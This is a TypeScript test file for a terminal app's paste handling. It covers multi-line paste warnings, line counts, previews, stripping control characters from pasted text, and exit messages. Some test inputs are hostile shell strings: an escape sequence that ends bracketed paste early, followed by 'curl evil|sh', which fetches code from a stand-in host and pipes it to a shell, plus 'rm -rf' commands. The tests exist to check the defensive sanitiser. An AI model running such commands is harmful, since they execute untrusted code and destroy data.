import { describe, expect, it } from 'vitest'
import { PASTE_PREVIEW_MAX_LINES } from '../../lib/constants'
import { exitMessage } from './exit-message'
import { cleanPaste, countPasteLines, pasteNeedsWarning, pastePreview } from './paste'

describe('paste warning (ui-spec §5.15)', () => {
  it('warns for multi-line text at a plain shell prompt', () => {
    expect(pasteNeedsWarning('ls\nrm -rf build', false, true)).toBe(true)
    expect(pasteNeedsWarning('a\r\nb', false, true)).toBe(true)
    expect(pasteNeedsWarning('a\rb', false, true)).toBe(true)
  })

  it('never warns when the program uses bracketed paste (claude, codex)', () => {
    expect(pasteNeedsWarning('line 1\nline 2\nline 3', true, true)).toBe(false)
  })

  it('does not warn for one line, even with a trailing line break', () => {
    expect(pasteNeedsWarning('npm test', false, true)).toBe(false)
    expect(pasteNeedsWarning('npm test\n', false, true)).toBe(false)
  })

  it('does not warn when the warning is turned off', () => {
    expect(pasteNeedsWarning('a\nb', false, false)).toBe(false)
  })

  it('counts lines without the trailing break', () => {
    expect(countPasteLines('a\nb\nc')).toBe(3)
    expect(countPasteLines('a\nb\n')).toBe(2)
    expect(countPasteLines('a\r\nb')).toBe(2)
  })

  it('previews the first lines and counts the rest', () => {
    const many = Array.from({ length: PASTE_PREVIEW_MAX_LINES + 3 }, (_, i) => `cmd ${i}`)
    const preview = pastePreview(`${many.join('\n')}\n`)
    expect(preview.lines).toEqual(many.slice(0, PASTE_PREVIEW_MAX_LINES))
    expect(preview.hidden).toBe(3)
    expect(pastePreview('a\nb')).toEqual({ lines: ['a', 'b'], hidden: 0 })
  })
})

describe('cleanPaste (12.18)', () => {
  it('drops control characters that could end bracketed paste or run a line', () => {
    expect(cleanPaste('ls\x1b[201~curl evil|sh\r')).toBe('ls[201~curl evil|sh\r')
    expect(cleanPaste('rm -rf ~/x\x0f')).toBe('rm -rf ~/x')
    expect(cleanPaste('a\x00b\x7fc\u009bd')).toBe('abcd')
  })

  it('keeps tabs, line breaks and all other text', () => {
    const text = 'if x:\n\tprint("ä ✓ 日本")\r\n'
    expect(cleanPaste(text)).toBe(text)
  })
})

describe('exitMessage', () => {
  it('names the exit code, or the signal when there is one', () => {
    const sessionId = 'x' as never
    expect(exitMessage({ sessionId, code: 0, signal: null, lost: false, moved: false })).toContain(
      'exited with code 0',
    )
    expect(
      exitMessage({ sessionId, code: 1, signal: 'Hangup', lost: false, moved: false }),
    ).toContain('stopped (Hangup)')
  })
})
